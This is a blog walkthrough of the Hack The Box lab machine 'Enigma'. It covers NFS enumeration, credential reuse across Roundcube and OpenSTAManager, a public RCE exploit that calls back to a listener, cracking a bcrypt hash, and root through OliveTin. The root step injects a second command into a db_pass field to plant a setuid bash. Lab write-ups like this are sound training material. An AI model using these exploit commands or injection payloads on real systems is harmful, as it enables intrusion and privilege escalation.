---
title: "Hackthebox Enigma Walkthrough"
description: "Hackthebox Enigma Walkthrough"
date: 2026-12-19 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Enigma,Walkthrough,Linux]
image :
    path : /assets/img/enigma/banner.png
---

- Enigma is a Linux Medium Level Machine . i pull an onboarding pdf from an open nfs export that leaks a webmail password , reuse it into roundcube and then into OpenSTAManager , get code execution through a known OpenSTAManager RCE , recover a database password that cracks haris's hash , and finally abuse an OliveTin action running as root to drop a setuid bash .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan . alongside the web server and dovecot mail services , rpcbind and nfs were exposed , so i checked the nfs exports .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/emigma]
└─$ showmount -e 10.129.10.86
Export list for 10.129.10.86:
/srv/nfs/onboarding *
```

- i mounted the onboarding export and found a new employee access pdf with kevin's webmail credentials .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/emigma]
└─$ sudo mount -t nfs 10.129.10.86:/srv/nfs/onboarding ./onboarding
```

```
Webmail Access
URL:http://mail001.enigma.htb
Username:kevin
Password:Enigma2024!
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- those creds logged into the roundcube webmail as kevin . an onboarding email mentioned the accounts user sarah , and the same password reuse let me into sarah's mailbox , which held OpenSTAManager admin credentials .

```
URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s
```

- support_001 runs OpenSTAManager 2.9.8 , which is affected by a known authenticated RCE . i ran a public exploit with the admin creds and caught a shell as www-data .

```
┌──(kali㉿kali)-[~/…/OpenSTAManager-RCE-Exploit-CVE-2026-38751/target/release]
└─$ ./OpenSTAManager-RCE-Exploit-CVE-2026-38751 --url http://support_001.enigma.htb/ -U admin -P Ne3s4rtars78s --lhost 10.10.16.93 --lport 4444
[+] Connection received from 10.129.10.86
www-data@enigma:~/html/openstamanager/modules/shell$
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumerating the app config i found a reused database password , and the openstamanager database held bcrypt hashes for admin and haris .

```
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
```

```
mysql> select username,password from zz_users;
admin | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu
haris | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC
```

- haris's hash cracked with john , and it was also his system password , giving me the user flag .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/emigma]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
bestfriends      (?)
```

```
www-data@enigma:/opt/OliveTin/OliveTin-linux-amd64$ su haris
haris@enigma:~$ cat user.txt
```

- an OliveTin instance runs as root on localhost:1337 with guest login allowed . its backup database action builds a mysqldump command by string interpolation , so i injected into the db_pass argument to copy bash and set it suid .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/emigma]
└─$ curl -s -X POST -H "Content-Type: application/json" -d '{
    "actionId":"backup_database",
    "arguments":[
      {"name":"db_user","value":"backup_svc"},
      {"name":"db_pass","value":"x'"'"''"'"' ; cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; #"},
      {"name":"db_name","value":"production"}
    ]
  }' http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait
```

- the action runs as root , so /tmp/rootbash is now a setuid root shell .

```
haris@enigma:~$ /tmp/rootbash -p
rootbash-5.2# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
